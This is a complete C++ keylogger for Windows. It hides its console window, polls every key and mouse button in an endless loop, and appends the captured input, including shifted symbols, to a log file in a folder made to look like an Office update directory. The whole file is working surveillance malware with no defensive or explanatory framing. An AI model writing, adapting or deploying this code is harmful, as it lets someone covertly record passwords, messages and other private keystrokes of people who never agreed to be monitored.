#include <iostream>
#include <windows.h>
#include <winuser.h>
#include <fstream>
using namespace std;

int main()
{
    ShowWindow(GetConsoleWindow(),SW_HIDE);
    char c;
    while (true)
    {
      for (c=8;c<=127;c++)
      {
        if ( GetAsyncKeyState(c)== -32767 )
        {
            fstream write ("C://ProgramData//Ofiice_Update//kv1",ios::app);
            if ( (c>64)&&(c<91) && !(GetKeyState(VK_CAPITAL)) && !(GetKeyState(VK_SHIFT)) )
            {
                c+=32;
                write << c;
            }
            else if ( (c>64)&&(c<91) )
            {
                write << c;
            }
            else
            {
                switch (c)
                {
                    case 49 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "!" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 50 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "@" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 51 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "#" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 52 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "$" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 53 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "%" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 54 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "^" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 55 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "&" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 56 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "*" ;
                    }
                    else
                    {
                        write << c ;
                    }

                    break ;
                    case 57 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << "(" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 48 :
                    if(GetAsyncKeyState(VK_SHIFT))
                    {
                        write << ")" ;
                    }
                    else
                    {
                        write << c ;
                    }
                    break ;
                    case 8 :
                        {
                            write << "<Backspace>" ;
                        }
                    break ;
                    case 9 :
                        {
                            write << "<Tab>" ;
                        }
                    break ;
                    case 27 :
                        {
                            write << "<Esc>" ;
                        }
                    break ;
                    case 32 :
                        {
                            write << "<Space>" ;
                        }
                    break ;
                    case 13 :
                        {
                            write << "<Enter>\n" ;
                        }
                    break ;
                    case 46 :
                        {
                            write << "<Delete>" ;
                        }
                    break ;
                    case VK_LBUTTON :
                        {
                            write << "<Left Click>" ;
                        }
                    break ;
                    case VK_RBUTTON :
                        {
                            write << "<Right Click>" ;
                        }
                    break ;
                    case VK_MBUTTON :
                        {
                            write << "<Scroll Click>" ;
                        }
                    break ;
                    case 96 :
                        {
                            write << "0" ;
                        }
                    break ;
                    case 97 :
                        {
                            write << "1" ;
                        }
                    break ;
                    case 98 :
                        {
                            write << "2" ;
                        }
                    break ;
                    case 99 :
                        {
                            write << "3" ;
                        }
                    break ;
                    case 100 :
                        {
                            write << "4" ;
                        }
                    break ;
                    case 101 :
                        {
                            write << "5" ;
                        }
                    break ;
                    case 102 :
                        {
                            write << "6" ;
                        }
                    break ;
                    case 103 :
                        {
                            write << "7" ;
                        }
                    break ;
                    case 104 :
                        {
                            write << "8" ;
                        }
                    break ;
                    case 105 :
                        {
                            write << "9" ;
                        }
                    break ;
                    case 110 :
                        {
                            write << "." ;
                        }
                    break ;
                    case 107 :
                        {
                            write << "+" ;
                        }
                    break ;
                    case 109 :
                        {
                            write << "-" ;
                        }
                    break ;
                    case 106 :
                        {
                            write << "*" ;
                        }
                    break ;
                    case 111 :
                        {
                            write << "/" ;
                        }
                    break ;
                }
            }
        }
      }

    }

    return 0;
}
